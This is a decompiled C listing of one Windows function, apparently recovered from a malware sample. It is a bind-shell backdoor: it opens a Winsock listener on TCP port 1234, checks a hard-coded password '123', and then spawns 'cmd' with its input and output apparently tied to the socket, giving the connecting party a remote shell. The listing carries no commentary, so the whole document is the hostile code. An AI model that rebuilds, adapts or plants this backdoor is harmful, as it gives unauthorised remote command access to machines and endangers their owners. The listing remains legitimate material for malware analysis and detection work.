void VM_1()
{
    unsigned int *v0;  // [bp-0x1490]
    void* v1;  // [bp-0x1340]
    unsigned int *v2;  // [bp-0x300], Other Possible Types: void*
    char v4;  // [bp-0x2cc]
    unsigned int v5;  // [bp-0x2bc]
    void* v6;  // [bp-0x2b4]
    void* v7;  // [bp-0x2b0]
    unsigned int v8;  // [bp-0x290]
    unsigned short v9;  // [bp-0x28c]
    void* v10;  // [bp-0x288]
    unsigned int v11;  // [bp-0x284]
    unsigned int v12;  // [bp-0x280]
    unsigned int v13;  // [bp-0x27c]
    char v14;  // [bp-0x274]
    unsigned short v15;  // [bp-0xe4]
    unsigned short v16;  // [bp-0xe2]
    unsigned int v17;  // [bp-0xe0]
    char v18;  // [bp-0xd4]
    unsigned int *v20;  // eax
    unsigned int *v21;  // esi
    unsigned int v22;  // eax
    unsigned int v23;  // eax
    void* v24;  // ebx
    unsigned int *v25;  // eax
    unsigned int *v26;  // esi
    unsigned int v27;  // eax

    WSAStartup(514, &v14);
    v20 = WSASocketA(2, 1, 6, NULL, 0, 0);
    v15 = 2;
    v21 = v20;
    (unsigned short)v22 = htons(1234);
    v16 = v22;
    v23 = htonl(0);
    v17 = v23;
    v24 = 0;
    bind(v21, &v15, 16);
    v2 = v21;
    listen(v2, 1);
    v25 = accept(v2, &v15, v24);
    v26 = v25;
    memset(&v18, v24, 0xc8);
    recv(v26, &v18, 200, v24);
    v27 = strcmp(&v18, "123");
    v2 = v24;
    v1 = v2;
    v0 = v26;
    if (!v27)
    {
        send(v0, "Hai there! =)", 13, v2);
        v5 = 68;
        v9 = 0;
        v13 = 2;
        v12 = 2;
        v11 = 2;
        v8 = 257;
        v7 = v1;
        v6 = v1;
        v10 = v1;
        CreateProcessA(v1, "cmd", v1, v1, 1, v1, v1, v1, &v5, &v4);
    }
    else
    {
        send(v0, "Invalid Password", 16, v2);
        closesocket(v0);
    }
    return;
}
